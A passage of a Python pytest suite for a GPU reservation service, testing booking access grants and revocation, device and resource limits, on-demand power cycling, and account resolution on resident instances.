        None, {**TOKEN, "user_id": "user-2", "username": "bob"}, _request(lane.resident_id, start=start, indices=[1])
    )
    alice = gpu_access.linux_username(TOKEN["username"], USER)
    vm.ssh_commands.clear()
    await gpu_resident.access_tick(now=start)
    assert {(args[1], args[4]) for args in _access_calls(vm, "grant")} == {
        (alice, "0"),
        ("bob", "1"),
    }
    assert (await base._read_reservation(a["reservation_id"])).status == "active"
    assert (await base._read_reservation(b["reservation_id"])).status == "active"
    vm.ssh_commands.clear()
    await gpu_resident.access_tick(now=start + timedelta(hours=1))
    assert _access_calls(vm, "revoke") == [["revoke", alice, a["reservation_id"], "0"]]
    assert (await base._read_reservation(a["reservation_id"])).resource_released_at is not None
    assert (await base._read_reservation(b["reservation_id"])).status == "active"
    # The regular check then knows only the booking that goes on, with the GPU it was given.
    vm.ssh_commands.clear()
    await gpu_resident.resident_tick(now=start + timedelta(hours=1))
    assert _access_calls(vm, "sync") == [["sync", f"active:bob:{b['reservation_id']}:off:1:off"]]
    with pytest.raises(HTTPException, match="gpu_resident_has_open_reservations"):
        await gpu_resident.remove_resident(TOKEN, lane.resident_id)


async def test_resident_metrics_parse_gpu_labels_and_keep_missing_gpu_unavailable(store, monkeypatch):
    from app.api.compute import instance_metrics

    await _seed_resident(store, gpu_count=3)
    await _seed_resident(store, name="single", gpu_count=1)
    ts = int(NOW.timestamp())
    aggregate = AsyncMock(return_value={"series": [{"ts": ts, "value": 20.0}], "status": "available"})
    devices = AsyncMock(
        return_value=[
            ({"gpu": "2"}, [(ts, 0.0)]),
            ({"gpu": "0"}, [(ts, 40.0)]),
            ({}, [(ts, 10.0)]),
            ({"gpu": "9"}, [(ts, 99.0)]),
            ({"gpu": "1"}, []),
        ]
    )
    monkeypatch.setattr(instance_metrics, "_metric_series", aggregate)
    monkeypatch.setattr(instance_metrics, "query_range_multi", devices)
    result = await gpu_resident.resident_metrics(TOKEN, NOW - timedelta(hours=1), NOW)
    lane, single = result["lanes"]
    assert set(lane["metrics"]) == {"cpu", "memory", "gpu_util", "gpu_mem"}
    assert single["gpu_metrics"] == {}
    for metric in ("gpu_util", "gpu_mem"):
        assert lane["gpu_metrics"][0][metric]["series"] == [{"ts": ts, "value": 40.0}]
        assert lane["gpu_metrics"][1][metric] == {"series": [], "unit": "%", "status": "unavailable"}
        assert lane["gpu_metrics"][2][metric]["series"] == [{"ts": ts, "value": 0.0}]
    assert devices.await_count == 2
    assert all("by (instance_id, gpu)" in call.args[0] for call in devices.await_args_list)


async def test_update_reloads_the_revision_after_waiting_for_the_resident_lock(store, monkeypatch):
    await _seed_mode(store)
    lane = await _seed_resident(store, gpu_count=2)
    start = floor_to_step(NOW) + timedelta(hours=1)
    original = await gpu_resident.create_resident_reservation(
        None, TOKEN, _request(lane.resident_id, start=start, indices=[0])
    )

    async def lock_after_other_edit(session, domain, profiles):
        assert gpu_resident._resident_lock(lane.resident_id) in profiles
        async with store() as prior:
            stored = await prior.get(GpuReservation, original["reservation_id"])
            stored.revision = "e" * 32
            stored.gpu_indices = [1]
            await prior.commit()

    monkeypatch.setattr(base, "_lock_profiles", lock_after_other_edit)
    with pytest.raises(HTTPException, match="gpu_reservation_changed"):
        await gpu_resident.update_resident_reservation(
            None,
            TOKEN,
            original["reservation_id"],
            UpdateResidentReservationRequest(
                revision=original["revision"],
                starts_at=start,
                ends_at=start + timedelta(hours=1),
                ssh_public_key=ED25519,
                gpu_indices=[0],
            ),
        )
    assert (await base._read_reservation(original["reservation_id"])).gpu_indices == [1]


@pytest.mark.parametrize(
    ("status", "instance_id", "released"),
    [("active", "srv-a", False), ("waiting_capacity", "srv-a", False), ("scheduled", None, True)],
)
async def test_owner_finishes_a_started_booking_early(store, status, instance_id, released):
    await _seed_mode(store)
    lane = await _seed_resident(store)
    now = datetime.now(UTC).replace(microsecond=0)
    row = await _reservation_row(
        store,
        lane,
        status=status,
        start=now - timedelta(minutes=5),
        end=now + timedelta(hours=1),
        instance_id=instance_id,
    )
    result = await base.finish_reservation(object(), TOKEN, row.reservation_id)
    assert result["status"] == "completed"
    stored = await base._read_reservation(row.reservation_id)
    assert stored.ends_at < _naive(now + timedelta(minutes=1))
    # An issued login stays unreleased until the worker has revoked it.
    assert (stored.resource_released_at is not None) is released


async def test_booking_cannot_be_finished_before_it_starts(store):
    await _seed_mode(store)
    lane = await _seed_resident(store)
    now = datetime.now(UTC).replace(microsecond=0)
    row = await _reservation_row(
        store, lane, status="scheduled", start=now + timedelta(hours=1), end=now + timedelta(hours=2)
    )
    with pytest.raises(HTTPException) as error:
        await base.finish_reservation(object(), TOKEN, row.reservation_id)
    assert (error.value.status_code, error.value.detail) == (409, "gpu_reservation_not_started")


@pytest.mark.parametrize("management", ["managed", "linked", "external"])
@pytest.mark.parametrize(
    "setting",
    [
        {},
        {"gpu_device_limit_enabled": None},
        {"gpu_device_limit_enabled": "true"},
        {"gpu_device_limit_enabled": 1},
        {"gpu_device_limit_enabled": False},
        [],
    ],
)
def test_gpu_device_limit_defaults_off(management, setting):
    resident = SimpleNamespace(management=management, instance_request=setting)
    assert not gpu_resident.gpu_resident_capabilities.gpu_device_limit_enabled(resident)
    assert gpu_resident_ssh._limit_argument(resident, [1]) == "off"


async def test_upgrade_sync_of_active_booking_without_gpu_limit_setting(store, vm):
    resident = await _pin_vm(await _seed_resident(store, gpu_count=2), vm)
    row = await _reservation_row(
        store,
        resident,
        status="active",
        instance_id="srv-a",
        start=NOW - timedelta(hours=1),
        end=NOW + timedelta(hours=1),
    )
    assert "gpu_device_limit_enabled" not in resident.instance_request
    vm.ssh_commands.clear()
    vm.guest_output["sync"] = f"limit {row.access_user} {row.reservation_id} not_enforced disabled -\n".encode()
    await gpu_resident._sync_accounts(resident, resident.floating_ip, resident.ssh_host_key, NOW)
    assert _access_calls(vm, "sync") == [["sync", f"active:{row.access_user}:{row.reservation_id}:off:all:off"]]
    assert not _access_calls(vm, "grant")
    current = await base._read_reservation(row.reservation_id)
    assert base._gpu_device_limit_dto(current, NOW)["reason"] == "disabled"


async def test_gpu_device_limit_setting_and_observation(store, vm, monkeypatch):
    resident = await _pin_vm(await _seed_resident(store, gpu_count=2), vm)
    row = await _reservation_row(
        store,
        resident,
        status="active",
        instance_id="srv-a",
        start=NOW - timedelta(hours=1),
        end=NOW + timedelta(hours=1),
    )
    path = f"/api/v1/gpu-reservations/resident-instances/{resident.resident_id}/gpu-device-limit"
    assert (await _call(_api(monkeypatch, manager=False), "PUT", path, json={"enabled": False})).status_code == 403
    manager = _api(monkeypatch, manager=True)
    assert (await _call(manager, "PUT", path, json={"enabled": "false"})).status_code == 422
    with pytest.raises(HTTPException) as exc:
        await gpu_resident.set_gpu_device_limit({**TOKEN, "domain_id": "other"}, resident.resident_id, False)
    assert exc.value.status_code == 404
    for payload in ({"enabled": True}, {"enabled": True, "confirm_active_bookings": False}):
        response = await _call(manager, "PUT", path, json=payload)
        assert response.status_code == 409
        assert response.json()["detail"] == "gpu_resident_gpu_limit_confirmation_required"
    assert (
        await _call(manager, "PUT", path, json={"enabled": True, "confirm_active_bookings": "true"})
    ).status_code == 422
    assert (await gpu_resident._read_resident(resident.resident_id)).instance_request == resident.instance_request
    response = await _call(manager, "PUT", path, json={"enabled": True, "confirm_active_bookings": True})
    assert response.status_code == 200 and response.json() == {"gpu_device_limit_enabled": True}
    # Already on: a repeated PUT cannot reapply the setting and needs no confirmation.
    assert (await _call(manager, "PUT", path, json={"enabled": True})).status_code == 200
    resident = await gpu_resident._read_resident(resident.resident_id)
    vm.guest_output["sync"] = f"limit {row.access_user} {row.reservation_id} not_enforced bypass docker,sudo\n".encode()
    await gpu_resident._sync_accounts(resident, resident.floating_ip, resident.ssh_host_key, NOW)
    current = await base._read_reservation(row.reservation_id)
    assert base._gpu_device_limit_dto(current, NOW)["ways"] == ["docker", "sudo"]
    assert base._gpu_device_limit_dto(current, NOW + timedelta(minutes=6))["state"] == "unknown"
    response = await _call(manager, "PUT", path, json={"enabled": False})
    assert response.status_code == 200 and response.json() == {"gpu_device_limit_enabled": False}
    current = await base._read_reservation(row.reservation_id)
    assert base._gpu_device_limit_dto(current, NOW)["state"] == "unknown"
    resident = await gpu_resident._read_resident(resident.resident_id)
    assert gpu_resident._resident_dto(resident, manager=False)["gpu_device_limit_enabled"] is False


async def test_gpu_device_limit_opt_in_without_active_booking(store, monkeypatch):
    resident = await _seed_resident(store)
    booking = await _reservation_row(
        store, resident, status="scheduled", start=NOW - timedelta(minutes=1), end=NOW + timedelta(hours=1)
    )
    manager = _api(monkeypatch, manager=True)
    path = f"/api/v1/gpu-reservations/resident-instances/{resident.resident_id}/gpu-device-limit"
    assert (await _call(manager, "PUT", path, json={"enabled": True})).status_code == 200
    assert not await gpu_resident._claim_grant(booking, resident, NOW)  # stale OFF snapshot
    assert (await _call(manager, "PUT", path, json={"enabled": False})).status_code == 200
    assert await gpu_resident._claim_grant(booking, resident, NOW)
    # The booking is not active in storage yet, but the worker may already have opened access.
    assert (await _call(manager, "PUT", path, json={"enabled": True})).status_code == 409


@pytest.mark.parametrize(
    "stored",
    [
        None,
        True,
        {"enabled": True},
        {"enabled": 1, "cpu_percent": 50, "memory_percent": 50, "tasks_per_gpu": 1000},
        {"enabled": True, "cpu_percent": 101, "memory_percent": 50, "tasks_per_gpu": 1000},
        {"enabled": True, "cpu_percent": "50", "memory_percent": 50, "tasks_per_gpu": 1000},
    ],
)
def test_resource_limits_are_off_unless_stored_completely(stored):
    resident = SimpleNamespace(instance_request={"resource_limits": stored}, gpu_count=4)
    assert gpu_resident.gpu_resident_capabilities.resource_limits(resident)["enabled"] is False
    assert gpu_resident_ssh._resource_argument(resident, [1]) == "off"


def test_resource_share_follows_the_booked_gpus():
    setting = {"enabled": True, "cpu_percent": 100, "memory_percent": 90, "tasks_per_gpu": 8192}
    resident = SimpleNamespace(instance_request={"resource_limits": setting}, gpu_count=4)
    assert gpu_resident_ssh._resource_argument(resident, [1, 3]) == "2/4/100/90/8192"
    assert gpu_resident_ssh._resource_argument(resident, None) == "4/4/100/90/8192"
    resident.gpu_count = 0
    assert gpu_resident_ssh._resource_argument(resident, None) == "1/1/100/90/8192"


async def test_resource_limit_setting_grant_and_status(store, vm, monkeypatch):
    resident = await _pin_vm(await _seed_resident(store, gpu_count=4), vm)
    row = await _reservation_row(
        store,
        resident,
        status="active",
        instance_id="srv-a",
        start=NOW - timedelta(hours=1),
        end=NOW + timedelta(hours=1),
    )
    async with store() as session:
        (await session.get(GpuReservation, row.reservation_id)).gpu_indices = [2]
        await session.commit()
    monkeypatch.setattr(base, "_clock", lambda now=None: now or NOW)
    path = f"/api/v1/gpu-reservations/resident-instances/{resident.resident_id}/resource-limits"
    setting = {"enabled": True, "cpu_percent": 80, "memory_percent": 0, "tasks_per_gpu": 4096}
    assert (await _call(_api(monkeypatch, manager=False), "PUT", path, json=setting)).status_code == 403
    manager = _api(monkeypatch, manager=True)
    for wrong in (
        {"enabled": "true"},
        {"cpu_percent": 5},
        {"cpu_percent": 101},
        {"memory_percent": 9},
        {"tasks_per_gpu": 100},
        {"cpu_percent": 0, "tasks_per_gpu": 0},
        {"unknown": 1},
    ):
        assert (await _call(manager, "PUT", path, json={**setting, **wrong})).status_code == 422
    with pytest.raises(HTTPException) as exc:
        await gpu_resident.set_resource_limits({**TOKEN, "domain_id": "other"}, resident.resident_id, setting)
    assert exc.value.status_code == 404
    refused = await _call(manager, "PUT", path, json=setting)
    assert refused.status_code == 409
    assert refused.json()["detail"] == "gpu_resident_resource_limit_confirmation_required"
    response = await _call(manager, "PUT", path, json={**setting, "confirm_active_bookings": True})
    assert response.status_code == 200 and response.json() == {"resource_limits": setting}
    assert (await _call(manager, "PUT", path, json=setting)).status_code == 200  # Nothing changes.

    current = await gpu_resident._read_resident(resident.resident_id)
    key = f"{row.access_user} {row.reservation_id}"
    vm.guest_output["sync"] = f"limit {key} not_enforced disabled -\nresources {key} enforced - - 640 - 4096\n".encode()
    vm.ssh_commands.clear()
    await gpu_resident._sync_accounts(current, current.floating_ip, current.ssh_host_key, NOW)
    entry = f"active:{row.access_user}:{row.reservation_id}:off:2:1/4/80/0/4096"
    assert _access_calls(vm, "sync") == [["sync", entry]]
    booking = await base._read_reservation(row.reservation_id)
    seen = base._resource_limit_dto(booking, NOW)
    assert (seen["state"], seen["cpu_percent"], seen["memory_mib"], seen["tasks"]) == ("enforced", 640, None, 4096)
    assert "setting" not in seen and "resources" not in base._gpu_device_limit_dto(booking, NOW)
    assert base._resource_limit_dto(booking, NOW + timedelta(minutes=6))["state"] == "unknown"
    async with store() as session:
        status = await gpu_resident._resource_limit_status(session, resident.resident_id)
    assert status == {"active": 1, "enforced": 1, "unknown": 0, "reasons": []}

    # An answer to the setting from before the change is not shown for the new one.
    off = {**setting, "enabled": False}
    assert (await _call(manager, "PUT", path, json=off)).status_code == 200
    await gpu_resident._sync_accounts(current, current.floating_ip, current.ssh_host_key, NOW)
    booking = await base._read_reservation(row.reservation_id)
    assert base._resource_limit_dto(booking, NOW)["state"] == "unknown"


async def test_resource_limit_change_before_a_grant_is_read_again(store, monkeypatch):
    resident = await _seed_resident(store)
    booking = await _reservation_row(
        store, resident, status="scheduled", start=NOW - timedelta(minutes=1), end=NOW + timedelta(hours=1)
    )
    setting = {"enabled": True, "cpu_percent": 80, "memory_percent": 80, "tasks_per_gpu": 0}
    await gpu_resident.set_resource_limits(TOKEN, resident.resident_id, setting)
    assert not await gpu_resident._claim_grant(booking, resident, NOW)
    assert await gpu_resident._claim_grant(booking, await gpu_resident._read_resident(resident.resident_id), NOW)


async def test_registered_power_requires_manager_confirmation_and_managed_instance(store, monkeypatch):
    local = await _seed_resident(store)
    linked = await _seed_resident(store, name="linked", management="linked")
    external = await _seed_resident(store, name="external", management="external")
    protected = await _seed_resident(store, name="reboot-protected")
    removing = await _seed_resident(store, name="removing", status="removing")
    async with store() as session:
        row = await session.get(GpuResidentInstance, protected.resident_id)
        row.instance_request = {**row.instance_request, "reboot_allowed": False}
        await session.commit()
    foreign = await _seed_resident(store, name="foreign", domain_id="foreign")

    def path(resident):
        return f"/api/v1/gpu-reservations/resident-instances/{resident.resident_id}/power"

    body = {"mode": "on_demand", "confirm_shutdown": True}
    assert (await _call(_api(monkeypatch, manager=False), "PUT", path(local), json=body)).status_code == 403
    app = _api(monkeypatch, manager=True)
    assert (await _call(app, "PUT", path(local), json={"mode": "on_demand"})).status_code == 409
    for resident in (linked, external, protected):
        rejected = await _call(app, "PUT", path(resident), json=body)
        assert rejected.status_code == 409 and rejected.json()["detail"] == "gpu_resident_power_unsupported"
    for resident in (foreign, removing):
        assert (await _call(app, "PUT", path(resident), json=body)).status_code == 404
    response = await _call(app, "PUT", path(local), json=body)
    assert response.status_code == 200
    assert response.json()["mode"] == "on_demand"


def test_power_lead_boundary():
    now = datetime(2026, 12, 26, tzinfo=UTC)
    earliest = now + base.on_demand_lead()
    assert base.on_demand_lead_minutes() == 30
    base.require_lead(earliest, now)
    with pytest.raises(HTTPException, match="gpu_reservation_start_too_soon"):
        base.require_lead(earliest - timedelta(microseconds=1), now)


# --- booking power, whole cycle -----------------------------------------------


async def _non_resident(factory, **kwargs):
    lane = await _seed_resident(factory, ssh_host_key="pinned", **kwargs)
    async with factory() as session:
        row = await session.get(GpuResidentInstance, lane.resident_id)
        row.instance_request = {**row.instance_request, gpu_resident_power.MODE_KEY: "on_demand"}
        await session.commit()
    return await gpu_resident._read_resident(lane.resident_id)


@pytest.fixture
def guest(vm, monkeypatch):
    """The guest is idle and accepts the shutdown; no disk is busy."""
    calls = AsyncMock(return_value=0)
    monkeypatch.setattr(gpu_resident_ssh, "run_status", calls)
    monkeypatch.setattr(gpu_resident_power, "_disk_work", lambda *_: False)
    monkeypatch.setattr(gpu_resident_power, "checkpoint", AsyncMock())
    return calls


async def _look(lane, vm, native, now):
    vm.server = _server(lane, status=native)
    row = await gpu_resident._read_resident(lane.resident_id)
    async with gpu_resident._resident_connection(row) as conn:
        await gpu_resident_power.advance(conn, row, vm.server, now)
    return await gpu_resident._read_resident(lane.resident_id)


async def test_non_resident_cycle_stops_when_idle_and_starts_once_for_a_booking(store, vm, guest):
    await _seed_mode(store)
    lane = await _non_resident(store)
    now = datetime.now(UTC).replace(microsecond=0)
    assert (await _look(lane, vm, "ACTIVE", now)).status == "stopping"
    assert guest.await_count == 1
    assert (await _look(lane, vm, "SHUTOFF", now + timedelta(minutes=2))).status == "off"
    assert vm.started == []

    start = now + timedelta(hours=3)
    await _reservation_row(store, lane, status="scheduled", start=start, end=start + timedelta(hours=1))
    assert (await _look(lane, vm, "SHUTOFF", start - timedelta(minutes=45))).status == "off"
    stale = await gpu_resident._read_resident(lane.resident_id)
    due = start - timedelta(minutes=30)
    assert (await _look(lane, vm, "SHUTOFF", due)).status == "starting"
    # A second worker that read the row before the first one claimed the start sends nothing.
    async with gpu_resident._resident_connection(stale) as conn:
        await gpu_resident_power._start(conn, stale, due)
    assert vm.started == ["srv-a"]


async def test_two_workers_shut_an_idle_instance_down_once(store, vm, guest):
    await _seed_mode(store)
    lane = await _non_resident(store)
    stale = await gpu_resident._read_resident(lane.resident_id)
    now = datetime.now(UTC)
    vm.server = _server(lane)
    async with gpu_resident._resident_connection(lane) as conn:
        assert await gpu_resident_power._stop(conn, lane, now)
        assert not await gpu_resident_power._stop(conn, stale, now)
    assert guest.await_count == 1


@pytest.mark.parametrize(
    ("status", "start", "end"),
    [("active", -60, 30), ("scheduled", 20, 80), ("scheduled", 45, 105)],
)
async def test_current_and_closely_following_bookings_keep_it_on(store, vm, guest, status, start, end):
    await _seed_mode(store)
    lane = await _seed_resident(store, ssh_host_key="pinned")
    now = datetime.now(UTC)
    await _reservation_row(
        store, lane, status=status, start=now + timedelta(minutes=start), end=now + timedelta(minutes=end)
    )
    power = await gpu_resident_power.set_mode(
        TOKEN, lane.resident_id, UpdateResidentPowerRequest(mode="on_demand", confirm_shutdown=True)
    )
    assert power["mode"] == "on_demand"
    assert (await _look(lane, vm, "ACTIVE", now)).status == "ready"
    guest.assert_not_awaited()


async def test_busy_guest_stays_on_says_why_and_is_asked_again_only_later(store, vm, guest):
    await _seed_mode(store)
    lane = await _non_resident(store)
    guest.return_value = 42
    now = datetime.now(UTC)
    for minutes in (0, 1, 4):
        row = await _look(lane, vm, "ACTIVE", now + timedelta(minutes=minutes))
        assert (row.status, gpu_resident_power.dto(row)["kept_on"]) == ("ready", "guest_busy")
    assert guest.await_count == 1
    await _look(lane, vm, "ACTIVE", now + timedelta(minutes=6))
    assert guest.await_count == 2


async def test_disk_work_and_unreadable_disks_keep_it_on(store, vm, guest, monkeypatch):
    await _seed_mode(store)
    lane = await _non_resident(store)
    now = datetime.now(UTC)
    for minutes, disks, reason in ((0, Mock(return_value=True), "protection"), (6, Mock(side_effect=OSError), None)):
        monkeypatch.setattr(gpu_resident_power, "_disk_work", disks)
        row = await _look(lane, vm, "ACTIVE", now + timedelta(minutes=minutes))
        assert (row.status, gpu_resident_power.dto(row)["kept_on"]) == ("ready", reason or "usage_unknown")
    guest.assert_not_awaited()


async def test_only_a_non_resident_booking_has_to_start_a_lead_time_ahead(store, vm):
    await _seed_mode(store)
    resident = await _seed_resident(store, name="always-on")
    sleeping = await _non_resident(store, name="sleeping", status="off")
    soon = floor_to_step(datetime.now(UTC)) + timedelta(minutes=30)  # 15 to 30 minutes ahead
    await gpu_resident.create_resident_reservation(object(), TOKEN, _request(resident.resident_id, start=soon))
    with pytest.raises(HTTPException, match="gpu_reservation_start_too_soon"):
        await gpu_resident.create_resident_reservation(object(), TOKEN, _request(sleeping.resident_id, start=soon))
    later = soon + timedelta(minutes=15)
    booked = await gpu_resident.create_resident_reservation(
        object(), TOKEN, _request(sleeping.resident_id, start=later)
    )
    assert booked["status"] == "scheduled"  # An instance that is switched off can be booked.


async def test_back_to_resident_switches_a_stopped_instance_on_again(store, vm, guest):
    await _seed_mode(store)
    lane = await _non_resident(store)
    now = datetime.now(UTC)
    await _look(lane, vm, "ACTIVE", now)
    await _look(lane, vm, "SHUTOFF", now + timedelta(minutes=2))
    await gpu_resident_power.set_mode(TOKEN, lane.resident_id, UpdateResidentPowerRequest(mode="resident"))
    assert (await _look(lane, vm, "SHUTOFF", now + timedelta(minutes=3))).status == "starting"
    assert vm.started == ["srv-a"]


async def test_switch_to_resident_retries_an_exhausted_non_resident_start(store, vm):
    await _seed_mode(store)
    lane = await _non_resident(store, status="starting")
    power = gpu_resident_power
    now = datetime.now(UTC)
    due = now + timedelta(seconds=30)
    async with store() as session:
        row = await session.get(GpuResidentInstance, lane.resident_id)
        row.instance_request = {
            **row.instance_request,
            power.KEY: {
                "state": power.STARTING,
                "attempts": power.START_ATTEMPTS,
                "since": base._db_time(now - timedelta(hours=1)).isoformat(),
                "next_at": base._db_time(due).isoformat(),
                "boots": [180],
            },
        }
        row.last_error_code = power.FAILED
        await session.commit()

    await power.set_mode(TOKEN, lane.resident_id, UpdateResidentPowerRequest(mode="resident"))
    await _look(lane, vm, "SHUTOFF", now)
    assert vm.started == []  # Do not bypass the prior attempt's cooldown.
    started = await _look(lane, vm, "SHUTOFF", due)
    assert vm.started == ["srv-a"]
    assert power.record(started)["attempts"] == 1
    assert power.record(started)["since"] == base._db_time(due).isoformat()
    assert power.record(started)["boots"] == [180]
    assert started.last_error_code is None


@pytest.mark.parametrize("status", ["pending", "starting", "resizing", "off", "stopping"])
async def test_power_mode_changes_during_lifecycle_without_rewriting_the_status(store, status):
    lane = await _seed_resident(store, status=status)
    for mode in ("on_demand", "resident"):
        result = await gpu_resident_power.set_mode(
            TOKEN, lane.resident_id, UpdateResidentPowerRequest(mode=mode, confirm_shutdown=True)
        )
        assert result["mode"] == mode
        assert (await gpu_resident._read_resident(lane.resident_id)).status == status


async def test_the_account_the_guest_resolved_is_used_for_access_sync_and_withdrawal(store, vm):
    await _seed_mode(store)
    lane = await _pin_vm(await _seed_resident(store), vm)
    start = NOW.replace(microsecond=0)
    row = await _reservation_row(store, lane, status="scheduled", start=start, end=start + timedelta(hours=1))
    resolved = gpu_access.suffixed_linux_username(row.access_user, row.user_id)
    vm.guest_output["resolve"] = f"account {resolved}\n".encode()
    vm.ssh_commands.clear()
    await gpu_resident._grant(row, start)

    stored = await base._read_reservation(row.reservation_id)
    assert (stored.status, stored.access_user) == ("active", resolved)
    access = base._access_dto(stored)
    assert access["user"] == resolved and access["command"].endswith(f"{resolved}@{lane.floating_ip}")
    resolve, grant = (_access(command) for command, _ in vm.ssh_commands)
    identity = hashlib.sha256(row.user_id.encode()).hexdigest()
    assert resolve == ["resolve", row.access_user, resolved, identity, "", lane.ssh_user]
    assert grant[:2] == ["grant", resolved]

    vm.ssh_commands.clear()
    await gpu_resident._maintain_resident(await gpu_resident._read_resident(lane.resident_id), start)
    await gpu_resident._revoke(await base._read_reservation(row.reservation_id), start + timedelta(hours=1))
    assert _access_calls(vm, "sync") == [["sync", f"active:{resolved}:{row.reservation_id}:off:all:off"]]
    assert _access_calls(vm, "revoke") == [["revoke", resolved, row.reservation_id, "all"]]


@pytest.mark.parametrize(
    "output",
    [b"", b"account root\n", b"account Bad.Name\n", b"account a\naccount b\n", b"account agm_06d968ff9f\n"],
)
async def test_an_unusable_resolution_opens_nothing(store, vm, output):
    await _seed_mode(store)
    lane = await _pin_vm(await _seed_resident(store), vm)
    start = NOW.replace(microsecond=0)
    row = await _reservation_row(store, lane, status="scheduled", start=start, end=start + timedelta(hours=1))
    vm.guest_output["resolve"] = output
    vm.ssh_commands.clear()
    await gpu_resident._grant(row, start)
    stored = await base._read_reservation(row.reservation_id)
    assert (stored.status, stored.instance_id, stored.access_user) == ("waiting_capacity", None, row.access_user)
    assert [_access(command)[0] for command, _ in vm.ssh_commands] == ["resolve"]


async def test_only_an_unambiguous_earlier_owner_may_keep_a_record_without_an_identity(store):
    lane = await _seed_resident(store)
    start = NOW.replace(microsecond=0)
    end = start + timedelta(hours=1)
    new = await _reservation_row(store, lane, status="scheduled", start=start, end=end)
    assert not await gpu_resident._legacy_account_owner(new)
    earlier = await _reservation_row(store, lane, status="completed", start=start, end=end, instance_id="srv-a")
    assert await gpu_resident._legacy_account_owner(new)
    async with store() as session:
        (await session.get(GpuReservation, earlier.reservation_id)).user_id = "somebody-else"
        await session.commit()
    assert not await gpu_resident._legacy_account_owner(new)


async def test_ambiguous_grant_replays_the_same_account(store, vm):
    lane = await _pin_vm(await _seed_resident(store), vm)
    booking = await _reservation_row(store, lane, status="scheduled", start=NOW, end=NOW + timedelta(hours=1))
    vm.reject_actions = {"grant"}
    await gpu_resident._grant(booking, NOW)
    claimed = await base._read_reservation(booking.reservation_id)
    assert claimed.status == "waiting_capacity"
    assert claimed.instance_id == lane.instance_id
    await gpu_resident._set_resident(lane.resident_id, {"starting"}, "ready", now=NOW)
    vm.reject_actions.clear()
    vm.ssh_commands.clear()
    await gpu_resident._grant(claimed, NOW + timedelta(seconds=2))
    assert [_access(cmd)[0] for cmd, _ in vm.ssh_commands] == ["grant"]
    assert (await base._read_reservation(booking.reservation_id)).status == "active"


async def test_foreign_gpu_processes_are_reported_without_holding_the_next_booking(store, vm):
    lane = await _pin_vm(await _seed_resident(store), vm)
    ended = await _reservation_row(
        store, lane, status="active", start=NOW - timedelta(hours=1), end=NOW, instance_id=lane.instance_id
    )
    new = await _reservation_row(store, lane, status="scheduled", start=NOW, end=NOW + timedelta(hours=1))
    assert not await gpu_resident._claim_grant(new, lane, NOW)
    blocked = await base._read_reservation(new.reservation_id)
    assert (blocked.status, blocked.last_error_code) == ("waiting_capacity", "gpu_resident_previous_booking_cleanup")
    vm.guest_output["revoke"] = (
        b'end {"clean":false,"found":[],"cleared":[],"remaining":[{"name":"python","pid":42}],'
        b'"remaining_count":1,"issues":["booked_gpu_busy"]}\n'
    )
    await gpu_resident.access_tick(now=NOW)
    released = await base._read_reservation(ended.reservation_id)
    assert released.resource_released_at is not None
    assert released.session_end_report["issues"] == ["booked_gpu_busy"]
    assert (await base._read_reservation(new.reservation_id)).status == "active"


async def test_deadlines_do_not_wait_for_slow_residents_or_other_servers(store, monkeypatch):
    await _seed_mode(store)
    for index in range(16):
        await _seed_resident(store, name=f"slow-{index}", instance_id=f"srv-{index}")
    lane = await _seed_resident(store, name="booked", instance_id="srv-booked")
    other = await _seed_resident(store, name="other", instance_id="srv-other")
    boundary = NOW + timedelta(seconds=1)
    clock = NOW
    slow = await _reservation_row(store, other, status="scheduled", start=NOW, end=NOW + timedelta(hours=1))
    booking = await _reservation_row(store, lane, status="scheduled", start=boundary, end=boundary + timedelta(hours=1))
    health_started, other_started, granted = asyncio.Event(), asyncio.Event(), asyncio.Event()
    block = asyncio.Event()
    seen = []
    real_sleep = asyncio.sleep

    async def fake_wait(delay):
        nonlocal clock
        await health_started.wait()
        await other_started.wait()
        if clock < boundary:
            assert delay == 1
            clock = boundary
        else:
            await block.wait()
        await real_sleep(0)

    async def health(*_):
        health_started.set()
        await block.wait()

    async def grant(row, now):
        if row.reservation_id == slow.reservation_id:
            other_started.set()
            await block.wait()
        assert row.reservation_id == booking.reservation_id
        seen.append(now)
        granted.set()

    monkeypatch.setattr(gpu_resident, "_access_clock", lambda now=None: now or clock)
    monkeypatch.setattr(gpu_resident, "_advance_resident", health)
    monkeypatch.setattr(gpu_resident, "_prepare_booking", AsyncMock())
    monkeypatch.setattr(gpu_resident, "_grant", grant)
    monkeypatch.setattr(gpu_resident, "_wait_for_access_deadline", fake_wait)
    health_task = asyncio.create_task(gpu_resident.resident_tick())
    access_task = asyncio.create_task(gpu_resident.access_loop())
    try:
        await asyncio.wait_for(granted.wait(), timeout=5)
        assert seen == [boundary]
        assert not health_task.done()
    finally:
        health_task.cancel()
        access_task.cancel()
        await asyncio.gather(health_task, access_task, return_exceptions=True)


async def test_bookings_of_a_quarter_hour_can_follow_each_other_without_a_gap(store):
    await _seed_mode(store)
    lane = await _seed_resident(store)
    start = floor_to_step(datetime.now(UTC)) + timedelta(hours=1)
    quarter = timedelta(minutes=15)
    for user, begin in [("user-1", start), ("user-2", start + quarter), ("user-3", start - quarter)]:
        booked = await gpu_resident.create_resident_reservation(
            None, {**TOKEN, "user_id": user, "username": user}, _request(lane.resident_id, start=begin, hours=0.25)
        )
        assert booked["status"] == "scheduled"
    with pytest.raises(HTTPException, match="gpu_resident_window_taken"):
        await gpu_resident.create_resident_reservation(
            None, {**TOKEN, "user_id": "user-4"}, _request(lane.resident_id, start=start, hours=0.25)
        )
    with pytest.raises(HTTPException, match="gpu_reservation_time_step_invalid"):
        await gpu_resident.create_resident_reservation(
            None, TOKEN, _request(lane.resident_id, start=start + timedelta(hours=1, minutes=10))
        )
